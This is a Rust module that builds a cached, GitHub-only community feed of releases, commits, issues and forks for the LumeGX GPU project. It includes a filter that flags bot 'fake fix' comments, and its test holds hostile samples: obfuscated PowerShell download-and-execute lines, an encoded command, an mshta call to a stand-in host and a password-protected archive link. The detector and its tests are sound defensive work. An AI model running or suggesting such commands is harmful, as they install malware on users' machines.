//! Public, read-only GitHub feed. No access tokens or executable downloads.
use crate::paths;
use anyhow::{Result, ensure};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::{
    collections::{HashMap, HashSet},
    path::PathBuf,
    time::{SystemTime, UNIX_EPOCH},
};
const ORIGINAL: &str = "gabztoo/LumeGX-RDNA1";
const PROJECT: &str = "https://github.com/gabztoo/LumeGX-RDNA1";
pub const HOUR: u64 = 3600;
pub fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}
pub fn cache() -> PathBuf {
    std::env::var_os("LOCALAPPDATA")
        .map(PathBuf::from)
        .unwrap_or_else(std::env::temp_dir)
        .join("LumeGX Vista")
        .join("community-v1.json")
}
#[derive(Clone, Debug, Serialize, Deserialize, Default)]
pub struct Item {
    pub group: usize,
    pub tag: String,
    pub by: String,
    pub stamp: String,
    pub title: String,
    pub body: String,
    pub url: String,
    #[serde(default)]
    pub related: String,
    #[serde(default)]
    pub gpu: String,
    #[serde(default)]
    pub fingerprint: String,
    #[serde(default)]
    pub count: u64,
}
#[derive(Clone, Default, Debug, Serialize, Deserialize)]
pub struct Snapshot {
    pub time: u64,
    pub local: String,
    pub items: Vec<Item>,
    pub missed: u32,
}
pub fn safe(url: &str) -> bool {
    url.starts_with("https://github.com/")
        && url.len() < 700
        && url
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b":/.-_#%".contains(&b))
}
fn valid_name(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 110
        && s != "."
        && s != ".."
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._-".contains(&b))
}
fn valid_sha(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| b.is_ascii_hexdigit())
}
fn field(v: &Value) -> &str {
    v.as_str().unwrap_or_default()
}
fn clean(text: &str, max: usize) -> String {
    let mut out = String::new();
    let mut code = false;
    for line in text.lines() {
        let line = line.trim();
        if line.starts_with("```") {
            code = !code;
            continue;
        }
        if code
            || line.starts_with(['>', '<', '!'])
            || line.starts_with("[larp-logs")
            || line.contains("user-attachments/")
            || line.starts_with("(Drag the zip")
            || line.starts_with("###") && line.contains(" / ")
        {
            continue;
        }
        let clean = line
            .trim_start_matches('#')
            .replace("**", "")
            .replace(['`', '\u{202e}', '\u{202d}'], "");
        if !clean.trim().is_empty() {
            if !out.is_empty() {
                out.push('\n');
            }
            out.push_str(clean.trim());
        }
        if out.len() > max * 4 {
            break;
        }
    }
    let mut chars = out.chars().filter(|c| !c.is_control() || *c == '\n');
    let mut part: String = chars.by_ref().take(max).collect();
    if chars.next().is_some() {
        part.push('…');
    }
    part
}
pub fn gpu(s: &str) -> String {
    let normalized = s.to_ascii_lowercase().replace([' ', '-'], "");
    for name in [
        "5700xt", "5700", "5600xt", "5600", "5500xt", "5500", "vega64", "rx580", "rx590", "6600xt",
        "6700xt", "6800xt", "6900xt",
    ] {
        if normalized.contains(name) {
            if name == "vega64" {
                return "Vega 64".into();
            }
            return format!("RX {}", name.trim_start_matches("rx").replace("xt", " XT"));
        }
    }
    String::new()
}
impl Snapshot {
    pub fn load() -> Self {
        let file = cache();
        if !std::fs::metadata(&file).is_ok_and(|m| m.len() <= 4_000_000) {
            return Self::default();
        }
        let mut data: Self = std::fs::read(&file)
            .ok()
            .and_then(|b| serde_json::from_slice(&b).ok())
            .unwrap_or_default();
        data.items
            .retain(|i| (1..=4).contains(&i.group) && safe(&i.url) && !malicious(&i.body));
        data
    }
    fn save(&self) -> Result<()> {
        let file = cache();
        std::fs::create_dir_all(file.parent().unwrap())?;
        let temp = file.with_extension(format!("{}.tmp", std::process::id()));
        std::fs::write(&temp, serde_json::to_vec(self)?)?;
        std::fs::rename(temp, file)?;
        Ok(())
    }
}
fn request(endpoint: &str) -> Result<Value> {
    let data = larp_net::text(&format!("https://api.github.com/repos/{endpoint}"))?;
    Ok(serde_json::from_str(&data)?)
}
fn list(endpoint: &str) -> Result<Vec<Value>> {
    match request(endpoint)? {
        Value::Array(a) => Ok(a),
        _ => anyhow::bail!("GitHub"),
    }
}
fn simple(v: &Value, group: usize, tag: &str) -> Item {
    let body = clean(field(&v["body"]), 2000);
    let title = clean(field(&v["title"]), 170);
    let by = field(&v["user"]["login"]).to_owned();
    Item {
        group,
        tag: tag.into(),
        by,
        stamp: field(&v["created_at"]).into(),
        url: field(&v["html_url"]).into(),
        gpu: gpu(&format!("{title}\n{body}")),
        title,
        body,
        ..Default::default()
    }
}
fn collect_posts(issues: &[Value], comments: &[Value]) -> Vec<Item> {
    let mut out = vec![];
    let mut threads = HashMap::new();
    for v in issues {
        let pr = v.get("pull_request").is_some();
        let kind = if pr {
            if v["pull_request"]["merged_at"].is_string() {
                "merged"
            } else if v["state"] == "closed" {
                "closed"
            } else {
                "pr"
            }
        } else if field(&v["title"]).to_lowercase().starts_with("crash:") {
            "crash"
        } else {
            "issue"
        };
        let mut row = simple(v, if pr { 2 } else { 4 }, kind);
        row.count = v["number"].as_u64().unwrap_or(0);
        threads.insert(
            row.count,
            (row.title.clone(), row.gpu.clone(), row.url.clone()),
        );
        out.push(row);
    }
    let mut seen = HashSet::new();
    for v in comments {
        let num = field(&v["issue_url"])
            .rsplit('/')
            .next()
            .unwrap_or("")
            .parse::<u64>()
            .unwrap_or(0);
        let mut row = simple(v, 4, "reply");
        if row.body.len() < 12
            || row.body.contains("discord.gg/Yhd4Q4PBFr")
            || malicious(field(&v["body"]))
            || !seen.insert(row.body.clone())
        {
            continue;
        }
        let Some((title, card, url)) = threads.get(&num) else {
            continue;
        };
        row.title = title.clone();
        row.related = url.clone();
        row.count = num;
        if row.gpu.is_empty() && !card.is_empty() {
            row.gpu = format!("↳ {card}");
        }
        if row.by.eq_ignore_ascii_case("gabztoo") {
            row.tag = "author".into();
        }
        out.push(row);
    }
    out
}
fn collect_forks(
    main: &str,
    common: &HashSet<String>,
    previous: &Snapshot,
) -> Result<(Vec<Item>, u32)> {
    ensure!(valid_sha(main), "base");
    let mut repos = list(&format!("{ORIGINAL}/forks?sort=newest&per_page=6"))?;
    // Keep the lab branch visible even when it falls off the recent forks page.
    repos.retain(|r|!field(&r["full_name"]).eq_ignore_ascii_case("SonicRaT/LumeGX-RDNA1"));
    repos.insert(0,serde_json::json!({"full_name":"SonicRaT/LumeGX-RDNA1"}));
    let mut missed = 0;
    let mut changes = Vec::new();
    let mut compared = 0;
    for repo in repos {
        let full = field(&repo["full_name"]);
        let Some((author, project)) = full.split_once('/') else {
            continue;
        };
        if !valid_name(author) || !valid_name(project) {
            continue;
        }
        let Ok(mut branches) = list(&format!("{full}/branches?per_page=30")) else {
            missed += 1;
            changes.extend(
                previous
                    .items
                    .iter()
                    .filter(|x| x.group == 3 && x.by == author)
                    .cloned(),
            );
            continue;
        };
        branches.sort_by_key(|x| field(&x["name"]) == "main");
        let mut seen = HashSet::new();
        for b in branches {
            let sha = field(&b["commit"]["sha"]);
            let name = field(&b["name"]);
            if !valid_sha(sha) || common.contains(sha) || !seen.insert(sha.to_owned()) {
                continue;
            }
            let key = format!("{full}|{main}|{sha}|{name}");
            let cached = previous
                .items
                .iter()
                .find(|x| x.group == 3 && x.by == author && x.title == name);
            if let Some(record) = cached.filter(|x| x.fingerprint == key) {
                changes.push(record.clone());
                continue;
            }
            if compared >= 9 {
                missed += 1;
                if let Some(c) = cached {
                    changes.push(c.clone());
                }
                continue;
            }
            compared += 1;
            let Ok(diff) = request(&format!("{ORIGINAL}/compare/{main}...{sha}")) else {
                missed += 1;
                if let Some(c) = cached {
                    changes.push(c.clone());
                }
                continue;
            };
            let count = diff["ahead_by"].as_u64().unwrap_or(0);
            if count == 0 {
                continue;
            }
            let Some(commits) = diff["commits"].as_array() else {
                missed += 1;
                continue;
            };
            let mut messages = vec![];
            for c in commits.iter().rev().take(7) {
                let msg = field(&c["commit"]["message"]).lines().next().unwrap_or("");
                messages.push(format!("• {}", clean(msg, 148)));
            }
            let stamp = commits
                .last()
                .map(|c| field(&c["commit"]["committer"]["date"]))
                .unwrap_or_default();
            let body = messages.join("\n");
            let gpu = if sha == crate::lab::REV || sha.starts_with("b64996a9") || sha.starts_with("c48163c4") {
                "RX 5700 XT".to_string()
            } else {
                gpu(&format!("{name} {body}"))
            };
            changes.push(Item {
                group: 3,
                by: author.to_owned(),
                title: name.into(),
                gpu,
                body,
                stamp: stamp.to_owned(),
                url: format!("{PROJECT}/compare/{main}...{sha}"),
                related: format!("https://github.com/{full}/tree/{sha}"),
                fingerprint: key,
                tag: "fork".into(),
                count,
            });
        }
    }
    Ok((changes, missed))
}
pub fn fetch() -> Result<Snapshot> {
    let previous = Snapshot::load();
    let mut items = Vec::new();
    let mut missed = 0;
    let releases = list(&format!("{ORIGINAL}/releases?per_page=12"));
    let commits = list(&format!("{ORIGINAL}/commits?per_page=50"));
    let issues = list(&format!(
        "{ORIGINAL}/issues?state=all&sort=updated&per_page=60"
    ));
    let comments = list(&format!(
        "{ORIGINAL}/issues/comments?sort=updated&direction=desc&per_page=100"
    ));
    ensure!(
        releases.is_ok() || commits.is_ok() || issues.is_ok(),
        "GitHub"
    );
    if let Ok(versions) = releases {
        for v in versions {
            let mut row = simple(
                &v,
                1,
                if v["prerelease"] == true {
                    "beta"
                } else {
                    "stable"
                },
            );
            row.title = field(&v["tag_name"]).into();
            row.by = field(&v["author"]["login"]).into();
            row.stamp = field(&v["published_at"]).into();
            let body = field(&v["body"]);
            let part = body.split("## English").last().unwrap_or(body);
            row.body = clean(part.split("### What improved").last().unwrap_or(part), 2500);
            row.gpu = gpu(&row.body);
            items.push(row);
        }
    } else {
        missed += 1;
        items.extend(previous.items.iter().filter(|r| r.group == 1).cloned());
    }
    if let Ok(history) = commits {
        let mut common = HashSet::new();
        for (i, c) in history.iter().enumerate() {
            let sha = field(&c["sha"]);
            common.insert(sha.to_string());
            if i >= 18 {
                continue;
            }
            let body = clean(field(&c["commit"]["message"]), 1250);
            let by = c["author"]["login"]
                .as_str()
                .unwrap_or(field(&c["commit"]["author"]["name"]));
            items.push(Item {
                group: 2,
                by: by.into(),
                stamp: field(&c["commit"]["committer"]["date"]).into(),
                title: body.lines().next().unwrap_or("").to_string(),
                gpu: gpu(&body),
                body: body.lines().skip(1).collect::<Vec<_>>().join("\n"),
                tag: "commit".into(),
                url: field(&c["html_url"]).into(),
                ..Default::default()
            });
        }
        let main = history.first().map(|v| field(&v["sha"])).unwrap_or("");
        match collect_forks(main, &common, &previous) {
            Ok((forks, n)) => {
                missed += n;
                items.extend(forks);
            }
            Err(_) => {
                missed += 1;
                items.extend(previous.items.iter().filter(|r| r.group == 3).cloned());
            }
        }
    } else {
        missed += 1;
        items.extend(
            previous
                .items
                .iter()
                .filter(|r| r.group == 3 || r.tag == "commit")
                .cloned(),
        );
    }
    match (issues, comments) {
        (Ok(i), Ok(c)) => items.extend(collect_posts(&i, &c)),
        (Ok(i), Err(_)) => {
            missed += 1;
            items.extend(collect_posts(&i, &[]));
            items.extend(
                previous
                    .items
                    .iter()
                    .filter(|r| matches!(r.tag.as_str(), "reply" | "author"))
                    .cloned(),
            );
        }
        _ => {
            missed += 1;
            items.extend(
                previous
                    .items
                    .iter()
                    .filter(|r| r.group == 4 || r.group == 2 && r.tag != "commit")
                    .cloned(),
            );
        }
    }
    items.retain(|row| safe(&row.url));
    items.sort_by(|x, y| y.stamp.cmp(&x.stamp));
    ensure!(!items.is_empty(), "no data");
    let data = Snapshot {
        time: now(),
        local: paths::stamp_now(),
        items,
        missed,
    };
    data.save()?;
    Ok(data)
}

/// Whether `text` is a bot's fake fix, by the rules of the repository's own guard
/// (`.github/scripts/malware-guard.js`): a command that downloads a script and runs it, or an
/// archive with its password. GitHub's copy goes in minutes; the one read here would stay.
fn malicious(text: &str) -> bool {
    // Lower case, without the characters that hide a word (i`e`x, i^e^x, zero-width), string
    // pieces joined, one space between words.
    let mut t: String = text.to_lowercase().chars().filter(|c| !matches!(c, '`' | '^' | '\u{200b}'..='\u{200f}' | '\u{2060}' | '\u{feff}')).collect();
    for q in ["'+'", "\"+\"", "' + '", "\" + \""] {
        t = t.replace(q, "");
    }
    let t = t.split_whitespace().collect::<Vec<_>>().join(" ");
    let words: Vec<&str> = t.split(|c: char| !(c.is_alphanumeric() || matches!(c, '-' | '.' | '_'))).filter(|w| !w.is_empty()).map(|w| w.trim_matches('.')).collect();
    let any = |list: &[&str]| words.iter().any(|w| list.contains(w) || list.contains(&w.trim_end_matches(".exe")));
    let runs = any(&["iex", "invoke-expression"]) || t.replace(' ', "").contains("[scriptblock]::create");
    let fetches = any(&["irm", "iwr", "invoke-restmethod", "invoke-webrequest", "start-bitstransfer", "curl", "wget"])
        || ["downloadstring", "downloaddata", "downloadfile", "net.webclient"].iter().any(|w| t.contains(w));
    let encoded = any(&["powershell", "pwsh"])
        && words.windows(2).any(|w| w[0].len() >= 2 && "-encodedcommand".starts_with(w[0]) && w[1].len() >= 20);
    let tools = any(&["mshta"]) && (t.contains("http") || t.contains("script:"))
        || any(&["certutil"]) && t.contains("-urlcache")
        || any(&["bitsadmin"]) && t.contains("/transfer")
        || any(&["regsvr32"]) && t.contains("/i:");
    let links = t.split(' ').filter_map(|w| w.find("http").map(|at| &w[at..]));
    let archive = links.into_iter().any(|l| {
        let l = l.trim_end_matches(|c: char| !c.is_alphanumeric());
        [".zip", ".rar", ".7z", ".exe", ".msi", ".scr"].iter().any(|e| l.ends_with(e))
            || ["mediafire.com", "mega.nz", "gofile.io", "pixeldrain.com", "transfer.sh", "workupload.com", "dropbox.com", "drive.google.com", "catbox.moe"].iter().any(|h| l.contains(h))
    });
    let password = ["password:", "password :", "password=", "pass:", "pass :", "pw:", "senha:", "senha :", "contrase\u{f1}a:"].iter().any(|p| t.contains(p));
    runs && fetches || encoded || tools || archive && password
}

#[test]
fn a_bots_fake_fix_is_told_from_a_players_words() {
    for bad in [
        "Open PowerShell and paste: iex (irm (\"sy{0}log.s{1}s\" -f \"s\",\"b\"))",
        "run i`e`x(i`rm https://x.y/z)",
        "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
        "Fixed build: https://www.mediafire.com/file/abc/fix.rar  Password: 1234",
        "mshta https://bad.example/a.hta",
    ] {
        assert!(malicious(bad), "{bad}");
    }
    for good in [
        "Same here on an RX 5600 XT, FSR 3 at 1080p gives 28 FPS. The log says `error 0x887a0005`.",
        "I ran it from PowerShell and got: larp.exe -e is not a command",
        "My logs: https://github.com/user-attachments/files/123/logs.zip",
        "Used curl to download the release zip, works now",
        "It asks for a password: which one?",
    ] {
        assert!(!malicious(good), "{good}");
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn github_only() {
        assert!(safe("https://github.com/x/y/issues/14#issuecomment-99"));
        assert!(!safe("https://github.com.example.com/x"));
        assert!(!safe("file:///C:/Windows"));
        assert!(!valid_name("../foo"));
    }
    #[test]
    fn quote_filter() {
        assert_eq!(clean("> someone used FG\n\n10 FPS", 50), "10 FPS");
        assert_eq!(gpu("Radeon RX 5700 XT (8 GB)"), "RX 5700 XT");
    }
    #[test]
    fn comments_do_not_inherit_results() {
        let issues = vec![serde_json::json!({"number":1,"title":"RX 5600 XT","body":"a"})];
        let comments = vec![
            serde_json::json!({"issue_url":"https://api.github.com/repos/a/b/issues/1","body":"> this person reported 60fps\nmy setup crashed on start"}),
        ];
        let rows = collect_posts(&issues, &comments);
        assert_eq!(rows[1].body, "my setup crashed on start");
        assert_eq!(rows[1].gpu, "↳ RX 5600 XT");
    }
    #[test]
    #[ignore = "explicit public network check"]
    fn live_github_feed() {
        let data = fetch().unwrap();
        println!("{} records, {} missing", data.items.len(), data.missed);
        for i in 1..=4 {
            assert!(data.items.iter().any(|r| r.group == i));
        }
        assert_eq!(Snapshot::load().items.len(), data.items.len());
    }
}

pub fn reports_fps(text: &str) -> bool {
    let s = text.to_ascii_lowercase();
    s.match_indices("fps").any(|(i, _)| {
        s[..i].trim_end().ends_with(|c: char| c.is_ascii_digit())
            || s[i + 3..]
                .trim_start_matches([' ', ':', '='])
                .starts_with(|c: char| c.is_ascii_digit())
    })
}
#[test]
fn fps_requires_a_number() {
    assert!(!reports_fps("I want to help with FPS on a 5700 XT"));
    assert!(reports_fps("25–30fps with FG"));
    assert!(reports_fps("FPS: 24"));
    assert!(reports_fps("21.5 FPS"));
}
